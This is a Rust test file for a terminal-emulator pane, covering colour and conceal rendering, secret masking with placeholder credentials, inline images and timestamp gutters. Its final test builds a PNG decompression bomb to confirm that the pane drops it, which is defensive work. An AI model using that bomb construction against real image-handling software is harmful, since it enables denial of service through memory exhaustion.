        assert_ne!(cell.bg, gold, "no solid block on Croft Loch");
        let (Color::Rgb(fr, fg, fb), Color::Rgb(br, bg, bb)) = (cell.fg, cell.bg) else {
            panic!("RGB inks on the match: {cell:?}");
        };
        assert!(br > bb + 24, "warm amber tint: {cell:?}");
        assert!(crate::theme::contrast_ratio((fr, fg, fb), (br, bg, bb)) >= 4.5);
        assert!(!cell.modifier.contains(Modifier::BOLD));
    }

    term.theme = crate::theme::Theme::BLACK;
    let mut buf = Buffer::empty(area);
    Widget::render(&mut term, area, &mut buf);
    for (x, y) in needle_cells(&buf) {
        assert_eq!(buf[(x, y)].bg, gold, "boxed theme keeps gold block");
        assert_eq!(buf[(x, y)].fg, Color::Black);
    }
}

/// Named ANSI colors resolve through the theme palette (and repaint on palette
/// swaps), SGR 2 renders `DIM`, SGR 9 renders `CROSSED_OUT`, and SGR 8 paints
/// blank while keeping real text for copy and SGR 8/9 on ANSI export (#1288).
#[test]
fn sgr_palette_faint_strikethrough_and_conceal_rendering() {
    let tmp = tempfile::tempdir().unwrap();
    let script = "s=QQ; h=hun; printf \"\\033[2J\\033[H\\033[31m${s}RED\\033[0m \\033[2m${s}GHOST\\033[0m\\n\\033[9mDONE\\033[0m [\\033[8m${h}ter2\\033[0m] PLAIN\\n\"; sleep 30";
    let mut term =
        PtyTerminal::new_running("/bin/sh", &[String::from("-c"), script.into()], tmp.path())
            .unwrap();
    wait_for_grid(&term, |ls| {
        ls.iter().any(|l| l.contains("DONE [hunter2] PLAIN"))
    });

    let area = Rect::new(0, 0, 60, 10);
    let render_rows = |term: &mut PtyTerminal| -> (Buffer, Vec<String>) {
        let mut buf = Buffer::empty(area);
        Widget::render(term, area, &mut buf);
        let rows = (0..area.height)
            .map(|y| (0..area.width).map(|x| buf[(x, y)].symbol()).collect())
            .collect();
        (buf, rows)
    };
    let find_word = |rows: &[String], word: &str| -> (u16, u16) {
        rows.iter()
            .enumerate()
            .find_map(|(y, r)| {
                let col = r.find(word)?;
                Some((r[..col].chars().count() as u16, y as u16))
            })
            .unwrap_or_else(|| panic!("{word:?} not rendered in {rows:?}"))
    };

    let (buf, rows) = render_rows(&mut term);
    let (rx, ry) = find_word(&rows, "QQRED");
    assert_eq!(
        buf[(rx, ry)].fg,
        Color::Rgb(0xcd, 0x31, 0x31),
        "SGR red maps through default palette"
    );
    let (gx, gy) = find_word(&rows, "QQGHOST");
    assert!(
        buf[(gx, gy)].modifier.contains(Modifier::DIM),
        "SGR 2 (faint) carries Modifier::DIM"
    );

    let (dx, dy) = find_word(&rows, "DONE");
    let row = &rows[dy as usize];
    assert!(!row.contains("hunter2"), "SGR 8 text paints blank: {row:?}");
    assert!(row.contains("DONE [       ] PLAIN"), "{row:?}");
    for x in dx..dx + 4 {
        assert!(buf[(x, dy)].modifier.contains(Modifier::CROSSED_OUT));
    }
    let (px, _) = find_word(&rows, "PLAIN");
    for x in px..px + 5 {
        assert!(
            !buf[(x, dy)]
                .modifier
                .intersects(Modifier::CROSSED_OUT | Modifier::HIDDEN)
        );
    }

    // Palette swap repaints SGR red.
    let mut palette = crate::theme::VSCODE_ANSI;
    palette[1] = (0x12, 0x34, 0x56);
    term.set_palette(palette);
    let (buf, rows) = render_rows(&mut term);
    let (rx, ry) = find_word(&rows, "QQRED");
    assert_eq!(buf[(rx, ry)].fg, Color::Rgb(0x12, 0x34, 0x56));

    // Conceal is paint-only: grid copy keeps text, ANSI export keeps SGR 8 & 9.
    let (lines, _) = term.grid_lines();
    assert!(lines.iter().any(|l| l.contains("DONE [hunter2] PLAIN")));
    let exported = term.grid_lines_ansi();
    let (_, raw) = exported
        .iter()
        .find(|(p, _)| p.contains("hunter2"))
        .expect("concealed row is exported");
    assert!(raw.contains("\x1b[9mDONE"), "{raw:?}");
    assert!(raw.contains("\x1b[8mhunter2"), "{raw:?}");
}

/// `grid_lines_ansi` round-trips bold and indexed colors through `ansi_text`
/// (#257), and `screen_ansi_wrapped` exports visible rows plus cursor position
/// (and `None` when hidden) (#356).
#[test]
fn ansi_grid_and_screen_export_preserve_sgr_and_cursor() {
    let tmp = tempfile::tempdir().unwrap();
    let term = PtyTerminal::new_running(
        "/bin/sh",
        &[
            String::from("-c"),
            String::from(
                "s=QQ; printf \"\\033[1;31m${s}RED\\033[0m plain\\n\\033[4;7H\"; sleep 30",
            ),
        ],
        tmp.path(),
    )
    .unwrap();
    wait_for_grid(&term, |ls| ls.iter().any(|l| l.contains("QQRED plain")));

    // grid_lines_ansi round-trip (#257).
    let exported = term.grid_lines_ansi();
    let (plain, raw) = exported
        .iter()
        .find(|(p, _)| p.contains("QQRED"))
        .expect("coloured row is exported");
    let mut style = crate::ansi_text::AnsiStyle::default();
    let parsed = crate::ansi_text::parse_line(raw, &mut style);
    assert_eq!(parsed.text.trim_end(), plain.trim_end());
    assert!(parsed.text.starts_with("QQRED plain"), "{:?}", parsed.text);
    let red = parsed
        .spans
        .iter()
        .find(|s| s.start == 0 && s.end >= 5)
        .unwrap_or_else(|| panic!("span covers red run: {:?} from {raw:?}", parsed.spans));
    assert_eq!(red.style.fg, Some(crate::ansi_text::AnsiColor::Indexed(1)));
    assert!(red.style.bold);
    let tail = parsed.spans.iter().find(|s| s.start >= 5);
    assert!(tail.is_none_or(|s| s.style.fg.is_none() && !s.style.bold));

    // screen_ansi_wrapped cursor and visible-screen scope (#356).
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(5);
    let (rows, cursor) = loop {
        let (rows, cursor) = term.screen_ansi_wrapped();
        if cursor == Some((3, 6)) || std::time::Instant::now() > deadline {
            break (rows, cursor);
        }
        std::thread::sleep(std::time::Duration::from_millis(20));
    };
    assert_eq!(cursor, Some((3, 6)), "CSI 4;7H is row 3, column 6");
    let (_, ansi, _) = rows
        .iter()
        .find(|(p, _, _)| p.contains("QQRED"))
        .expect("coloured row on screen");
    assert!(ansi.contains("\x1b[1;31mQQRED\x1b[0m plain"), "{ansi:?}");
    assert_eq!(rows.len(), term.term.lock().screen_lines());

    term.feed_bytes_for_test(b"\x1b[?25l");
    assert_eq!(term.screen_ansi_wrapped().1, None, "hidden cursor is None");
}

/// Wide CJK glyphs read back without spacer spaces and paint with a blank
/// spacer cell; tabs paint and export as spaces (overwriting stale cells) while
/// copy retains the literal `\t` (#1287).
#[test]
fn wide_chars_and_tabs_render_export_and_copy() {
    let tmp = tempfile::tempdir().unwrap();
    let mut term = PtyTerminal::new_running(
        "/bin/sh",
        &[
            String::from("-c"),
            String::from("printf '\\033[2J\\033[H日本語 ok 日X\\na\\tb\\n'; sleep 30"),
        ],
        tmp.path(),
    )
    .unwrap();
    let lines = wait_for_grid(&term, |ls| ls.iter().any(|l| l.starts_with("a       b")));
    assert!(
        lines.iter().any(|l| l.contains("日本語 ok")),
        "wide chars must read back contiguously; grid was: {lines:?}"
    );

    // Text/ANSI views blank tabs; selection copy keeps the tab.
    let tab_line = {
        let t = term.term.lock();
        let l = (0..t.screen_lines() as i32)
            .find(|&l| row_text_and_cols(&t, l).0.starts_with("a       b"))
            .expect("tab row on grid");
        assert!(row_text_and_cols(&t, l).0.starts_with("a       b"));
        l
    };
    let ansi = term.grid_lines_ansi();
    let tab_ansi = ansi
        .iter()
        .find(|(p, _)| p.starts_with("a       b"))
        .unwrap();
    assert!(!tab_ansi.0.contains('\t') && !tab_ansi.1.contains('\t'));

    term.set_selection(Some(Selection {
        anchor: (tab_line, 0),
        head: (tab_line, 8),
        block: false,
    }));
    assert!(
        term.selection_text().starts_with("a\t"),
        "copy keeps the tab: {:?}",
        term.selection_text()
    );
    term.set_selection(None);

    // Pre-fill buffer with 'X' so tab-gap cells must actively blank stale text (#1287).
    let area = Rect::new(0, 0, 40, 12);
    let mut buf = Buffer::empty(area);
    for cell in &mut buf.content {
        cell.set_symbol("X");
    }
    Widget::render(&mut term, area, &mut buf);

    let mut found_wide = false;
    let mut found_tab = false;
    for y in 0..area.height {
        for x in 0..area.width.saturating_sub(2) {
            if buf[(x, y)].symbol() == "日" {
                assert_eq!(buf[(x + 1, y)].symbol(), " ", "spacer cell must stay blank");
                if buf[(x + 2, y)].symbol() == "X" {
                    found_wide = true;
                }
            }
        }
        let row: Vec<String> = (0..area.width)
            .map(|x| buf[(x, y)].symbol().to_string())
            .collect();
        if let Some(a) = row.iter().position(|c| c == "a")
            && a + 8 < row.len()
            && row[a + 8] == "b"
        {
            assert!(
                row.iter().all(|c| !c.chars().any(char::is_control)),
                "no control char reaches the host terminal: {row:?}"
            );
            assert_eq!(
                row[a + 1..a + 8].concat(),
                " ".repeat(7),
                "tab gap must overwrite stale buffer cells with spaces: {row:?}"
            );
            found_tab = true;
        }
    }
    assert!(found_wide, "wide glyph followed by X must render");
    assert!(found_tab, "tabbed row must render with spaces to tab stop");
}

#[test]
fn rendering_terminal_rows_reuses_scratch_buffers_without_per_frame_allocations() {
    use ratatui::widgets::Widget;
    let tmp = tempfile::tempdir().unwrap();
    let mut pane = PtyTerminal::new_running(
        "/bin/sh",
        &[String::from("-c"), String::from("sleep 60")],
        tmp.path(),
    )
    .unwrap();
    let triggers = crate::triggers::TriggerSet::from_json(
        r##"[{"regex":"ERROR","action":"highlight","fg":"#ff0000"}]"##,
    )
    .with_builtin_redactions();
    pane.set_triggers(std::sync::Arc::new(triggers));
    let area = Rect::new(0, 0, 80, 12);
    let mut buf = ratatui::buffer::Buffer::empty(area);
    (&mut pane).render(area, &mut buf);
    assert!(
        pane.render_scratch.pane_cache_key.is_none(),
        "the cold frame skips cache sampling"
    );
    let ((), made) = crate::alloc_count::allocations_in(|| {
        (&mut pane).render(area, &mut buf);
    });
    assert_eq!(made, 0, "populating the cache on the first redraw");
    assert!(pane.render_scratch.pane_cache_key.is_some());
    pane.feed_bytes_for_test(
        b"\x1b[2J\x1b[H\
          ERROR first row\r\n\
          token AKIAIOSFODNN7EXAMPLE here\r\n\
          plain third row without secrets\r\n",
    );
    (&mut pane).render(area, &mut buf);
    let ((), made) = crate::alloc_count::allocations_in(|| {
        (&mut pane).render(area, &mut buf);
    });
    assert_eq!(
        made, 0,
        "steady-state terminal redraw should make 0 heap allocations, made {made}"
    );
    let inner = pane.last_inner;
    assert_eq!(buf[(inner.x, inner.y)].fg, Color::Rgb(0xff, 0x00, 0x00));
    assert_eq!(pane.redacted_on_screen, 1);
    let row1: String = (0..inner.width)
        .map(|x| buf[(inner.x + x, inner.y + 1)].symbol())
        .collect();
    assert!(
        row1.contains("••••••••••••••••••••") && !row1.contains("AKIAIOSFODNN7EXAMPLE"),
        "secret row must be masked: {row1:?}"
    );
    let row2: String = (0..inner.width)
        .map(|x| buf[(inner.x + x, inner.y + 2)].symbol())
        .collect();
    assert!(
        row2.starts_with("plain third row without secrets") && !row2.contains('•'),
        "plain row must not inherit mask glyphs: {row2:?}"
    );
    assert_ne!(
        buf[(inner.x, inner.y + 2)].fg,
        Color::Rgb(0xff, 0x00, 0x00),
        "plain row must not inherit highlight colour"
    );
}

/// Soft-wrapped secrets stay separated by trailing wrap-column spaces and get
/// masked across both wrapped rows, with `logical_row_text` reporting the wrap
/// offset.
#[test]
fn soft_wrapped_secrets_mask_across_rows_and_wrap_spaces() {
    let (_tmp, mut term) = quiet_pty();
    let set = crate::triggers::TriggerSet::default().with_builtin_redactions();

    // Space landing in column 22 still separates `Bearer` from the JWT.
    term.resize(22, 10);
    let jwt = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.c2lnbmF0dXJl";
    term.feed_bytes_for_test(format!("\x1b[2J\x1b[HAuthorization: Bearer {jwt}\r\n").as_bytes());
    let (lines, wraps, _) = term.grid_lines_wrapped();
    assert!(
        lines.concat().contains(&format!("Bearer {jwt}")),
        "{lines:?}"
    );
    let masked = crate::triggers::mask_rows(&lines, &wraps, &set).concat();
    assert!(!masked.contains("c2lnbmF0dXJl"), "{masked}");

    // Secret split across a soft wrap masks on both rows and maps its offset.
    term.resize(30, 10);
    let token = "ghp_abcdefghijklmnopqrstuvwxyz0123456789";
    term.feed_bytes_for_test(format!("\x1b[2J\x1b[Hexport GH={token}\r\n").as_bytes());
    let (lines, wraps, _) = term.grid_lines_wrapped();
    let masked = crate::triggers::mask_rows(&lines, &wraps, &set);
    let all = masked.concat();
    assert!(
        !all.contains("ghp_") && !all.contains("0123456789"),
        "{masked:?}"
    );
    let t = term.term.lock();
    let first = (0..t.screen_lines() as i32)
        .find(|&l| row_text_and_cols(&t, l).0.contains("export"))
        .unwrap();
    let (logical, offset) = logical_row_text(&t, first + 1);
    assert!(logical.contains(token), "{logical}");
    assert_eq!(offset, 30);
}

/// #360: a redact-trigger match paints as a run of mask glyphs of the
/// same width while the grid keeps the real text, so a click on the
/// mask can still recover it; the count feeds the status chip; a
/// reveal window paints the text as typed.
#[test]
fn redacted_spans_paint_as_masks_and_the_real_text_stays_recoverable() {
    let tmp = tempfile::tempdir().unwrap();
    let mut term = PtyTerminal::new_running(
        "/bin/sh",
        &[
            String::from("-c"),
            String::from(
                "printf 'key AKIAIOSFODNN7EXAMPLE end\\ntail AKIAIOSFODNN7EXAMPLE\\n'; sleep 30",
            ),
        ],
        tmp.path(),
    )
    .unwrap();
    wait_for_grid(&term, |ls| ls.iter().any(|l| l.starts_with("tail AKIA")));
    term.set_triggers(std::sync::Arc::new(
        crate::triggers::TriggerSet::default().with_builtin_redactions(),
    ));
    term.theme = crate::theme::Theme::BLACK;
    let area = Rect::new(0, 0, 60, 10);
    term.last_inner = Rect::new(1, 1, 58, 8);
    let mut buf = Buffer::empty(area);
    Widget::render(&mut term, area, &mut buf);
    let row_text = |buf: &Buffer, y: u16| -> String {
        (0..area.width)
            .map(|x| buf[(x, y)].symbol().to_string())
            .collect()
    };
    let rows: Vec<String> = (0..area.height).map(|y| row_text(&buf, y)).collect();
    let (y, line) = rows
        .iter()
        .enumerate()
        .map(|(y, l)| (y as u16, l.clone()))
        .find(|(_, l)| l.starts_with("\u{2502}key "))
        .unwrap_or_else(|| {
            panic!(
                "the key line rendered: {rows:#?} grid={:?} label={:?}",
                term.grid_lines().0,
                term.label()
            )
        });
    assert!(
        line.contains(&"\u{2022}".repeat(20)) && !line.contains("AKIA"),
        "the key paints as twenty masks: {line:?}"
    );
    assert!(line.contains(" end"), "text around the key is untouched");
    assert!(term.redacted_on_screen >= 1);

    let x = line.chars().position(|c| c == '\u{2022}').unwrap() as u16;
    assert_eq!(
        term.redacted_at(x, y).as_deref(),
        Some("AKIAIOSFODNN7EXAMPLE")
    );
    assert_eq!(term.redacted_at(x.saturating_sub(2), y), None);

    let (ty, tline) = rows
        .iter()
        .enumerate()
        .map(|(y, l)| (y as u16, l.clone()))
        .find(|(_, l)| l.starts_with("\u{2502}tail "))
        .expect("the tail line rendered");
    let tx = tline.chars().position(|c| c == '\u{2022}').unwrap() as u16;
    assert_eq!(
        term.redacted_at(tx, ty).as_deref(),
        Some("AKIAIOSFODNN7EXAMPLE")
    );
    assert!(tx + 24 < area.width - 1);
    assert_eq!(term.redacted_at(tx + 24, ty), None);

    term.reveal_redactions = true;
    let mut buf = Buffer::empty(area);
    Widget::render(&mut term, area, &mut buf);
    assert!(row_text(&buf, y).contains("AKIAIOSFODNN7EXAMPLE"));
    assert_eq!(term.redacted_on_screen, 0);
}

/// Notify triggers fire on completed output lines, including primary-screen
/// lines that share a single PTY chunk with an alt-screen entry.
#[test]
fn notify_triggers_fire_on_completed_lines_including_before_alt_entry() {
    let tmp = tempfile::tempdir().unwrap();
    let script = "read x; echo deploy ok; read y; printf 'deploy failed\\n\\033[?1049h'; sleep 1; printf '\\033[?1049l'; sleep 30";
    let mut term =
        PtyTerminal::new_running("/bin/sh", &[String::from("-c"), script.into()], tmp.path())
            .unwrap();
    let set = crate::triggers::TriggerSet::from_json(
        r#"[ { "regex": "deploy (\\w+)", "action": "notify", "message": "deploy went \\1" } ]"#,
    );
    assert!(set.has_events());
    term.set_triggers(std::sync::Arc::new(set));

    let await_hit = |term: &PtyTerminal, label: &str| {
        let mut waited = 0u32;
        loop {
            let hits = term.drain_trigger_hits();
            if !hits.is_empty() {
                return hits;
            }
            assert!(waited < 8000, "{label}: trigger never fired");
            std::thread::sleep(std::time::Duration::from_millis(40));
            waited += 40;
        }
    };

    term.write_input(b"\n");
    let hits = await_hit(&term, "normal line");
    assert_eq!(hits.len(), 1, "{hits:?}");
    assert_eq!(hits[0].action, crate::triggers::TriggerAction::Notify);
    assert_eq!(hits[0].message, "deploy went ok");

    term.write_input(b"\n");
    let hits = await_hit(&term, "primary line sharing chunk with alt entry");
    assert_eq!(hits.len(), 1, "{hits:?}");
    assert_eq!(hits[0].message, "deploy went failed");
}

// =========================================================================
// Inline images (OSC 1337), OSC protocols, OSC 133 marks & decorations
// =========================================================================

/// OSC 1337 inline images round-trip their payload with the right grid anchor,
/// and program-emitted wipes drop them with empty scrollback, populated
/// scrollback, or an alt-screen entry in the same chunk.
#[test]
fn inline_images_capture_anchor_and_clear_on_program_wipes() {
    let (png, b64) = tiny_png_b64();
    let tmp = tempfile::tempdir().unwrap();
    let script_path = tmp.path().join("img.sh");
    std::fs::write(
        &script_path,
        "printf 'before\\n'\n\
         printf '\\033]1337;File=inline=1:%s\\007\\n' \"$1\"\n\
         printf 'after\\n'\n\
         read x\n\
         printf '\\033[2J\\033[3J\\033[Hwiped1\\n'\n\
         read x\n\
         i=0; while [ $i -lt 60 ]; do echo fill-$i; i=$((i+1)); done\n\
         printf '\\033]1337;File=inline=1:%s\\007\\n' \"$1\"\n\
         printf 'img2\\n'\n\
         read x\n\
         printf '\\033[3J\\033[2Jwiped2\\n'\n\
         read x\n\
         printf '\\033]1337;File=inline=1:%s\\007\\n' \"$1\"\n\
         printf 'img3\\n'\n\
         read x\n\
         printf '\\033[2J\\033[3J\\033[?1049halt-owns-this'\n\
         sleep 1\n\
         printf '\\033[?1049lback\\n'\n\
         sleep 30\n",
    )
    .unwrap();
    let mut term = PtyTerminal::new_running(
        "/bin/sh",
        &[script_path.display().to_string(), b64],
        tmp.path(),
    )
    .unwrap();

    let await_image = |term: &PtyTerminal, label: &str| {
        let mut waited = 0u32;
        loop {
            let imgs = term.pane_images();
            if !imgs.is_empty() {
                return imgs;
            }
            assert!(waited < 8000, "{label}: inline image never captured");
            std::thread::sleep(std::time::Duration::from_millis(40));
            waited += 40;
        }
    };

    // Phase 1: payload + anchor verification, then zero-history screen wipe.
    wait_for_grid(&term, |ls| ls.iter().any(|l| l.trim_end() == "after"));
    let imgs = await_image(&term, "phase 1");
    assert_eq!(imgs.len(), 1);
    assert_eq!(imgs[0].data.as_slice(), png.as_slice());
    let (lines, top) = term.grid_lines();
    let before_row = lines
        .iter()
        .rposition(|l| l.trim_end() == "before")
        .expect("before line on grid") as i32
        + top;
    assert_eq!(imgs[0].line, before_row + 1);
    assert_eq!(
        term.term.lock().grid().history_size(),
        0,
        "precondition: empty scrollback before zero-history wipe"
    );
    term.write_input(b"\n");
    wait_for_grid(&term, |ls| ls.iter().any(|l| l.starts_with("wiped1")));
    assert!(
        term.pane_images().is_empty(),
        "zero-history wipe must drop captured images"
    );

    // Phase 2: populated scrollback ED 3 wipe.
    term.write_input(b"\n");
    wait_for_grid(&term, |ls| ls.iter().any(|l| l.trim_end() == "img2"));
    let _ = await_image(&term, "phase 2");
    assert!(
        term.term.lock().grid().history_size() > 0,
        "precondition: non-empty scrollback before ED 3 wipe"
    );
    term.write_input(b"\n");
    wait_for_grid(&term, |ls| ls.iter().any(|l| l.starts_with("wiped2")));
    assert!(
        term.pane_images().is_empty(),
        "ED 3 scrollback wipe must drop captured images"
    );

    // Phase 3: wipe followed immediately by alt-screen entry in one chunk.
    term.write_input(b"\n");
    wait_for_grid(&term, |ls| ls.iter().any(|l| l.trim_end() == "img3"));
    let _ = await_image(&term, "phase 3");
    term.write_input(b"\n");
    wait_for_grid(&term, |ls| ls.iter().any(|l| l.starts_with("back")));
    assert!(
        term.pane_images().is_empty(),
        "wipe preceding alt entry in one chunk must drop primary images"
    );
}

/// Both inline images and prompt marks anchor on the scroll clock so they keep
/// riding their rows through ring rotation once scrollback saturates.
#[test]
fn inline_image_and_prompt_mark_ride_scrollback_past_saturation() {
    use crate::shell_integration::OscEvent;
    let (_tmp, t) = quiet_pty();
    let mut pre = String::new();
    for i in 0..5200 {
        pre.push_str(&format!("pre-{i}\r\n"));
    }
    feed_pty(&t, pre.as_bytes());
    feed_pty(&t, b"image-anchor-row");
    t.push_image_for_test(vec![9, 9, 9]);
    feed_pty(&t, b"\r\n$ marker-prompt");
    t.push_mark_for_test(OscEvent::PromptStart, 0);
    feed_pty(&t, b"\r\n");

    let find = |prefix: &str| {
        let (lines, top) = t.grid_lines();
        top + lines.iter().position(|l| l.starts_with(prefix)).unwrap() as i32
    };
    assert_eq!(
        t.pane_images().pop().unwrap().line,
        find("image-anchor-row")
    );
    assert_eq!(t.marks_snapshot()[0].line, find("$ marker-prompt"));

    let mut post = String::new();
    for i in 0..60 {
        post.push_str(&format!("post-{i}\r\n"));
    }
    feed_pty(&t, post.as_bytes());
    assert_eq!(
        t.pane_images().pop().unwrap().line,
        find("image-anchor-row"),
        "image anchor must follow content through ring rotation"
    );
    assert_eq!(
        t.marks_snapshot()[0].line,
        find("$ marker-prompt"),
        "prompt mark must follow content through ring rotation"
    );
}

/// #953: Toggle Timestamps reserves a real right-hand gutter so the PTY wraps
/// inside the remaining columns and `HH:MM:SS` / `⚠ HH:MM:SS` never paints
/// over the tail of full-width lines; blank rows below the prompt after `clear`
/// do not display stale timestamps.
#[test]
fn timestamps_reserve_gutter_without_overwriting_output_or_cleared_rows() {
    let (_tmp, mut pane) = quiet_pty();
    pane.show_timestamps = true;
    let area = Rect::new(0, 0, 62, 10); // inner = 60 x 8; PTY cols = 49, gutter = 11
    let mut buf = Buffer::empty(area);
    (&mut pane).render(area, &mut buf);
    assert_eq!(
        pane.last_inner.width,
        60 - render::TIMESTAMP_GUTTER_COLS,
        "PTY width must shrink by the reserved timestamp gutter"
    );
    let cols = pane.last_inner.width as usize;

    // Emit a line that fills the entire PTY width ending in `status=FAILED`,
    // followed by a second line after a stall gap so the `⚠ HH:MM:SS` form is
    // exercised too.
    let mut prev = 0i64;
    let tail = "status=FAILED";
    let head = "x".repeat(cols - tail.len());
    let full_line = format!("{head}{tail}\r\n");
    feed_pty(&pane, full_line.as_bytes());
    pane.stamp_chunk_for_test(&mut prev, 1_000);
    let tail2 = "status=OK";
    let head2 = "y".repeat(cols - tail2.len());
    let full_line2 = format!("{head2}{tail2}\r\n");
    feed_pty(&pane, full_line2.as_bytes());
    pane.stamp_chunk_for_test(&mut prev, 1_000 + STALL_GAP_MS + 500);

    buf.reset();
    (&mut pane).render(area, &mut buf);
    let row_str =
        |b: &Buffer, y: u16| -> String { (1..61).map(|x| b[(x, 1 + y)].symbol()).collect() };
    let rows: Vec<String> = (0..8).map(|y| row_str(&buf, y)).collect();
    let expected_ts = clock::hhmmss(1_000);
    let r_failed = rows
        .iter()
        .find(|r| r.contains("status=FAILED"))
        .unwrap_or_else(|| panic!("expected full-width status=FAILED row in {rows:?}"));
    assert!(
        r_failed.contains(&expected_ts),
        "full-width row must keep both tail text and timestamp intact: {r_failed:?}"
    );
    let r_ok = rows
        .iter()
        .find(|r| r.contains("status=OK"))
        .unwrap_or_else(|| panic!("expected stalled full-width status=OK row in {rows:?}"));
    assert!(
        r_ok.contains('\u{26a0}'),
        "stalled full-width row must keep both tail text and stalled timestamp intact: {r_ok:?}"
    );

    // Clear screen (`CSI 2J CSI H`) and print a single prompt on row 0: blank
    // rows below the cursor must not show stale timestamps from before clear.
    feed_pty(&pane, b"\x1b[2J\x1b[H$ ");
    buf.reset();
    (&mut pane).render(area, &mut buf);
    let r1_after = row_str(&buf, 1);
    assert!(
        !r1_after.contains(':') && !r1_after.contains('\u{26a0}'),
        "blank row below prompt after clear must not show stale timestamp: {r1_after:?}"
    );
}

/// Every grid row from the top of the scrollback to the cursor: its text
/// (trailing blanks trimmed) and the arrival time stamped on it.
fn rows_with_times(pane: &PtyTerminal) -> Vec<(String, Option<u64>)> {
    let term = pane.term.lock();
    let top = term.grid().topmost_line().0;
    let cursor = term.grid().cursor.point.line.0;
    let texts: Vec<(i32, String)> = (top..=cursor)
        .map(|l| (l, row_text_and_cols(&term, l).0.trim_end().to_string()))
        .collect();
    drop(term);
    texts
        .into_iter()
        .map(|(l, text)| (text, pane.row_time(l)))
        .collect()
}

/// #953 review: turning timestamps on after output was printed re-wraps a
/// full-width row into the narrower grid instead of clipping it, so its tail
/// (`status=FAILED`) stays on screen, in find and in copy, with the row's
/// time beside both halves. Turning timestamps off joins the row again.
#[test]
fn opening_the_timestamp_gutter_rewraps_earlier_full_width_output() {
    let (_tmp, mut pane) = quiet_pty();
    let area = Rect::new(0, 0, 62, 10); // inner = 60 x 8
    let mut buf = Buffer::empty(area);
    (&mut pane).render(area, &mut buf);
    let tail = "status=FAILED";
    let line = format!("{}{tail}", "x".repeat(60 - tail.len()));
    feed_pty(&pane, format!("{line}\r\n$ ").as_bytes());
    let mut prev = 0i64;
    pane.stamp_chunk_for_test(&mut prev, 1_000);

    pane.show_timestamps = true;
    buf.reset();
    (&mut pane).render(area, &mut buf);
    let cols = usize::from(60 - render::TIMESTAMP_GUTTER_COLS);
    assert_eq!(usize::from(pane.grid_cols()), cols);
    let rows = rows_with_times(&pane);
    let (head, rest) = line.split_at(cols);
    assert!(
        rows.contains(&(head.to_string(), Some(1_000)))
            && rows.contains(&(rest.to_string(), Some(1_000))),
        "the full-width row must re-wrap whole, each half keeping its time: {rows:?}"
    );
    // The half on screen shows its time in the gutter.
    let shown = (0..8)
        .map(|y| {
            (1..61)
                .map(|x| buf[(x, 1 + y)].symbol())
                .collect::<String>()
        })
        .find(|r| r.starts_with(rest))
        .unwrap_or_else(|| panic!("the row's tail is not on screen"));
    assert!(shown.contains(&clock::hhmmss(1_000)), "{shown:?}");

    pane.show_timestamps = false;
    buf.reset();
    (&mut pane).render(area, &mut buf);
    assert_eq!(pane.grid_cols(), 60);
    let rows = rows_with_times(&pane);
    assert!(
        rows.contains(&(line.clone(), Some(1_000))),
        "closing the gutter joins the row again: {rows:?}"
    );
}

/// #953 review: a resize that re-wraps soft-wrapped output (the timestamps
/// gutter opening or closing, or the window changing width) carries each
/// row's arrival time with its text, rather than leaving the times on the
/// grid rows they were stamped on, where other lines' text lands.
#[test]
fn rewrapping_soft_wrapped_output_keeps_each_lines_arrival_time() {
    let (_tmp, mut pane) = quiet_pty();
    let area = Rect::new(0, 0, 62, 10); // inner = 60 x 8
    let mut buf = Buffer::empty(area);
    (&mut pane).render(area, &mut buf);
    let mut prev = 0i64;
    let lines = [
        ('a', 100, 1_000),
        ('b', 5, 2_000_000),
        ('c', 100, 4_000_000),
    ];
    for (i, &(ch, len, ms)) in lines.iter().enumerate() {
        let prompt = if i + 1 == lines.len() { "$ " } else { "" };
        feed_pty(
            &pane,
            format!("{}\r\n{prompt}", ch.to_string().repeat(len)).as_bytes(),
        );
        pane.stamp_chunk_for_test(&mut prev, ms);
    }
    let check = |pane: &PtyTerminal, cols: usize| {
        let rows = rows_with_times(pane);
        for &(ch, len, ms) in &lines {
            let own: Vec<_> = rows
                .iter()
                .filter(|(t, _)| t.starts_with(ch) && t.chars().all(|c| c == ch))
                .collect();
            assert_eq!(own.len(), len.div_ceil(cols), "{ch} rows: {rows:?}");
            assert!(
                own.iter().all(|(_, t)| *t == Some(ms)),
                "{ch} rows must keep their own time at {cols} columns: {rows:?}"
            );
        }
    };
    check(&pane, 60);

    pane.show_timestamps = true;
    (&mut pane).render(area, &mut buf);
    let narrow = usize::from(60 - render::TIMESTAMP_GUTTER_COLS);
    assert_eq!(usize::from(pane.grid_cols()), narrow);
    check(&pane, narrow);

    // The reader's next pass stamps only what it prints, not the rows the
    // re-wrap moved under its old idea of the cursor's row.
    feed_pty(&pane, b"ok\r\n$ ");
    pane.stamp_chunk_for_test(&mut prev, 6_000_000);
    check(&pane, narrow);

    pane.show_timestamps = false;
    (&mut pane).render(area, &mut buf);
    check(&pane, 60);
}

#[test]
fn osc1337_decompression_bomb_is_dropped_at_pty_ingest() {
    use base64::Engine as _;
    use std::io::Write as _;

    // Construct a minimal 1-bit grayscale PNG declaring 65535x8192 (536MP).
    fn chunk(out: &mut Vec<u8>, kind: &[u8; 4], data: &[u8]) {
        out.extend_from_slice(&(data.len() as u32).to_be_bytes());
        out.extend_from_slice(kind);
        out.extend_from_slice(data);
        let mut crc = flate2::Crc::new();
        crc.update(kind);
        crc.update(data);
        out.extend_from_slice(&crc.sum().to_be_bytes());
    }
    let mut ihdr = Vec::new();
    ihdr.extend_from_slice(&65_535u32.to_be_bytes());
    ihdr.extend_from_slice(&8192u32.to_be_bytes());
    ihdr.extend_from_slice(&[1, 0, 0, 0, 0]);
    let mut z = flate2::write::ZlibEncoder::new(Vec::new(), flate2::Compression::fast());
    z.write_all(&[0u8; 64]).unwrap();
    let idat = z.finish().unwrap();
    let mut bomb = b"\x89PNG\r\n\x1a\n".to_vec();
    chunk(&mut bomb, b"IHDR", &ihdr);
    chunk(&mut bomb, b"IDAT", &idat);
    chunk(&mut bomb, b"IEND", &[]);

    let b64 = base64::engine::general_purpose::STANDARD.encode(&bomb);
    let tmp = tempfile::tempdir().unwrap();
    let script = format!("printf '\\033]1337;File=inline=1:{b64}\\007\\nAFTER_BOMB\\n'; sleep 30");
    let term =
        PtyTerminal::new_running("/bin/sh", &[String::from("-c"), script], tmp.path()).unwrap();
    wait_for_grid(&term, |ls| ls.iter().any(|l| l.contains("AFTER_BOMB")));
    assert!(
        term.pane_images().is_empty(),
        "oversized OSC 1337 decompression bomb must be dropped before queuing"
    );
}

